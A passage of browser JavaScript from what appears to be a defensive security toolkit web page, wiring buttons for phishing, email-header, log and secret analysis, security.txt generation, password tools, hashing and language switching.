  wire("phClear","click",function(){ setVal("phInput",""); document.getElementById("phResult").hidden=true; document.getElementById("phEmpty").hidden=true; });

  wire("hdAnalyze","click",runHeaders);
  wire("hdSample","click",function(){ setVal("hdInput",HD_SAMPLE); runHeaders(); });
  wire("hdClear","click",function(){ setVal("hdInput",""); document.getElementById("hdResult").hidden=true; document.getElementById("hdEmpty").hidden=true; });

  wire("emAnalyze","click",runEmail);
  wire("emSampleBad","click",function(){ setVal("emInput",EM_SAMPLE_BAD); runEmail(); });
  wire("emSampleGood","click",function(){ setVal("emInput",EM_SAMPLE_GOOD); runEmail(); });
  wire("emClear","click",function(){ setVal("emInput",""); document.getElementById("emResult").hidden=true; document.getElementById("emEmpty").hidden=true; });

  wire("lgAnalyze","click",runLogs);
  wire("lgSample","click",function(){ setVal("lgInput",LG_SAMPLE); runLogs(); });
  wire("lgClear","click",function(){ setVal("lgInput",""); document.getElementById("lgResult").hidden=true; document.getElementById("lgEmpty").hidden=true; });

  wire("scAnalyze","click",runSecrets);
  wire("scSample","click",function(){ setVal("scInput",SC_SAMPLE); runSecrets(); });
  wire("scClear","click",function(){ setVal("scInput",""); document.getElementById("scResult").hidden=true; document.getElementById("scEmpty").hidden=true; });
  wire("pwInput","input",renderPassword);
  wire("pwToggle","click",function(){
    var inp=document.getElementById("pwInput");
    var show=inp.type==="password";
    inp.type=show?"text":"password";
    this.textContent=show?T("hide"):T("show");
    this.setAttribute("aria-pressed",show?"true":"false");
    inp.focus();
  });

  wire("stAnalyze","click",runSectxtValidate);
  wire("stSample","click",function(){ setVal("stInput",ST_SAMPLE); runSectxtValidate(); });
  wire("stClear","click",function(){ setVal("stInput",""); document.getElementById("stResult").hidden=true; document.getElementById("stEmpty").hidden=true; });
  wire("stModeVal","click",function(){ setSectxtMode("val"); });
  wire("stModeGen","click",function(){ setSectxtMode("gen"); });
  ["stContact","stExpires","stEncryption","stLangs","stCanonical","stPolicy","stAck"].forEach(function(id){
    wire(id,"input",refreshSectxtPreview); wire(id,"change",refreshSectxtPreview);
  });
  var exp=document.getElementById("stExpires");
  var d=new Date(Date.now()+300*86400000);
  exp.value=d.toISOString().slice(0,10);
  refreshSectxtPreview();
  wire("stCopy","click",function(){ var t=sectxtGenerated(); if(t) copyText(t); });
  wire("stDownload","click",function(){ var t=sectxtGenerated(); if(t){ downloadFile("security.txt",t+"\n"); toast(T("exportDone")); } });

  wire("genBtn","click",generatePassword);
  wire("genCopy","click",function(){ var v=document.getElementById("genOut").value; if(v) copyText(v); });
  wire("genLen","input",function(){ document.getElementById("genLenVal").textContent=this.value; });
  generatePassword();
  wire("hashBtn","click",runHash);
  wire("hashInput","keydown",function(e){ if(e.key==="Enter"&&(e.metaKey||e.ctrlKey)) runHash(); });

  wire("clReset","click",function(){ checklistState={}; renderChecklist(); });
  wire("pbReset","click",function(){ playbookState.done={}; renderPlaybook(); });

  wire("dlCopyCli","click",function(){ copyText("npx cybershield-check --help"); });
  wire("exportJson","click",function(){ doExport("json"); });
  wire("exportMd","click",function(){ doExport("md"); });
}
function setSectxtMode(mode){
  document.getElementById("stValPane").hidden=mode!=="val";
  document.getElementById("stGenPane").hidden=mode!=="gen";
  document.getElementById("stModeVal").setAttribute("aria-pressed",mode==="val"?"true":"false");
  document.getElementById("stModeGen").setAttribute("aria-pressed",mode==="gen"?"true":"false");
  if(mode==="gen") refreshSectxtPreview();
}
function setLanguage(lang){
  LANG=lang;
  applyI18n();
  renderChips();
  /* welcome bubble follows the UI language until a real conversation starts */
  if(!chatHasUserMsg){ document.getElementById("chatLog").innerHTML=""; welcomeMsg(); }
  renderChecklist();
  renderPlaybook();
  renderGuides();
  refreshSectxtPreview();
  renderPassword();
  if(RESULTS.generator) document.getElementById("genEntropy").textContent=T("pwEntropy")+": ~"+RESULTS.generator.entropyBits+" "+T("pwBits");
  /* re-run visible analyses so results follow the new language;
     phishing score is deterministic and identical across languages */
  if(document.getElementById("phInput").value.trim() && !document.getElementById("phResult").hidden) runPhishing();
  if(document.getElementById("hdInput").value.trim() && !document.getElementById("hdResult").hidden) runHeaders();
  if(document.getElementById("emInput").value.trim() && !document.getElementById("emResult").hidden) runEmail();
  if(document.getElementById("lgInput").value.trim() && !document.getElementById("lgResult").hidden) runLogs();
  if(document.getElementById("scInput").value.trim() && !document.getElementById("scResult").hidden) runSecrets();
  if(document.getElementById("stInput").value.trim() && !document.getElementById("stResult").hidden) runSectxtValidate();
  if(document.getElementById("hashInput").value && document.getElementById("hashResult").innerHTML) runHash();
}
document.querySelectorAll(".lang-switch button").forEach(function(b){
  b.addEventListener("click",function(){ setLanguage(b.getAttribute("data-lang")); });
});
buildShell();
applyI18n();
initAssistant();
initTools();
renderChecklist();
renderPlaybook();
renderGuides();
